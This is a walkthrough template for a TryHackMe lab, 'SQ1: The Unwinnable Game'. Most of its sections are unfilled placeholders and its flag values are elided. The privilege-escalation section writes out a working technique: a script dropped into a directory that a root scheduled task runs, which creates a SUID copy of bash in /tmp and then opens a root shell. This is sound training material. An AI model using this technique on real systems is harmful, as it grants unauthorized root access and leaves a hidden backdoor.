# TryHackme-Report
# Lab 5: Penetration Testing Walkthrough — SQ1: The Unwinnable Game

## 1. Target Information
* **Platform:** TryHackMe
* **Room Name:** SQ1: The Unwinnable Game
* **Room URL:** `https://tryhackme.com/room/sq1theunwinnablegame`
* **Difficulty:** Easy
* **Target IP:** `<TARGET_IP>`
* **Operating System:** Linux (Ubuntu)

---

## 2. Methodology
This assessment followed a standard penetration testing lifecycle:
1. **Reconnaissance & Enumeration:** Identifying open ports, running services, and hidden web endpoints.
2. **Vulnerability Analysis & Exploitation (Foothold):** Inspecting client-side logic, bypassing application restrictions, and gaining initial remote access.
3. **Post-Exploitation & Lateral Movement:** Enumerating local files, credentials, and user privileges to move across user accounts.
4. **Privilege Escalation:** Identifying misconfigurations, scheduled tasks, or writable scripts executed by privileged users to gain `root` access.

---

## 3. Step-by-Step Walkthrough

### Phase 1: Reconnaissance & Enumeration
Performed a full TCP port scan using Nmap to discover all exposed services:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

* **Findings:**
  * Summarize the open ports and services discovered (e.g., SSH on port 22, web server on port `<PORT>`).

![Nmap Scan Output](screenshots/01_nmap_scan.png)

---

### Phase 2: Initial Foothold (Flag 1 & Flag 2)
Navigated to the web application and inspected the client-side source code and network requests using Browser Developer Tools (`F12`).

* **Vulnerability Identified:** Briefly explain how the game/endpoint validated scores or handled user input.
* **Exploitation:** Detail the steps or payload used to bypass the game logic and obtain initial shell access.

```bash
# Paste the command or payload used for initial access
```

![Web Inspection and Initial Foothold](screenshots/02_foothold.png)

* **Flag 1:** `THM{...}`
* **Flag 2:** `THM{...}`

---

### Phase 3: Lateral Movement (Flag 3 & Flag 4)
Once on the system, enumerated user directories, hidden files, and command history to escalate privileges horizontally.

```bash
# Paste key enumeration commands used (e.g., ls -la, cat .bash_history)
```

* **Findings:** Explain what credentials, scripts, or configuration files were discovered and how they granted access to the next user (`operator`).

![Lateral Movement](screenshots/03_lateral_movement.png)

* **Flag 3:** `THM{...}`
* **Flag 4:** `THM{...}`

---

### Phase 4: Privilege Escalation to Root (Flag 5)
Enumerated processes and scheduled tasks running as `root`, identifying an automated task executing scripts inside `~/maintenance/`.

* **Exploitation:** Created a malicious script (`pwn.sh`) to copy `/bin/bash` to `/tmp/rb` with the SUID bit (`4755`) enabled, allowing privilege escalation to `root`:

```bash
mkdir -p ~/maintenance
cat >~/maintenance/pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rb
chmod 4755 /tmp/rb
cp /root/root.txt /tmp/root.txt
chmod 644 /tmp/root.txt
EOF
chmod +x ~/maintenance/pwn.sh
```

Once the automated job executed `pwn.sh`, spawned a privileged root shell and retrieved the final flag:

```bash
/tmp/rb -p
id
cat /tmp/root.txt
```

![Root Privilege Escalation](screenshots/04_root_flag.png)

* **Flag 5 (Root):** `THM{...}`

---

## 4. Summary of Captured Flags

| Milestone | Flag Value |
| :--- | :--- |
| **Flag 1** | `THM{...}` |
| **Flag 2** | `THM{...}` |
| **Flag 3** | `THM{...}` |
| **Flag 4** | `THM{...}` |
| **Flag 5 (Root)** | `THM{...}` |
